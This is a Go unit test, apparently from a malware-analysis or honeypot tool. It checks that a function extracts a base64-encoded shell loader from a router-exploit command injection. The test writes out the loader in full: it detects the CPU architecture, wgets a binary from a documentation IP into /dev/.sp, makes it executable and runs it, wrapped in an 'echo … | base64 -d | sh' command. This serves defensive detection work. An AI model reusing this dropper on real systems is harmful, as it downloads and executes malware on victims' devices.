package webapp

import (
	"encoding/base64"
	"strings"
	"testing"
)

// TestInlineBase64DropperFromAwkInjection checks that the command a router
// exploit's awk system() injection runs, a base64 loader piped to sh, yields
// the decoded script as a sample. The shape is the set_wifi_client spray of
// 2026-12-10, with a documentation address in place of the real one.
func TestInlineBase64DropperFromAwkInjection(t *testing.T) {
	script := `a=X7749;b=bea8;echo $a$b;A=$(uname -m);case $A in x86_64|amd64)A=x86_64;;esac;` +
		`for X in $A;do wget -qO /dev/.sp http://192.0.2.77:48180/spider.$X;chmod 755 /dev/.sp;/dev/.sp;done`
	cmd := "echo " + base64.StdEncoding.EncodeToString([]byte(script)) + "|base64 -d|sh"
	arts := ExtractInlineShellScripts(cmd, true)
	for _, a := range arts {
		if string(a.Data) == script {
			return
		}
	}
	names := make([]string, 0, len(arts))
	for _, a := range arts {
		names = append(names, a.Name+"="+strings.ReplaceAll(string(a.Data[:min(len(a.Data), 40)]), "\n", " "))
	}
	t.Errorf("decoded loader not extracted; got %q", names)
}
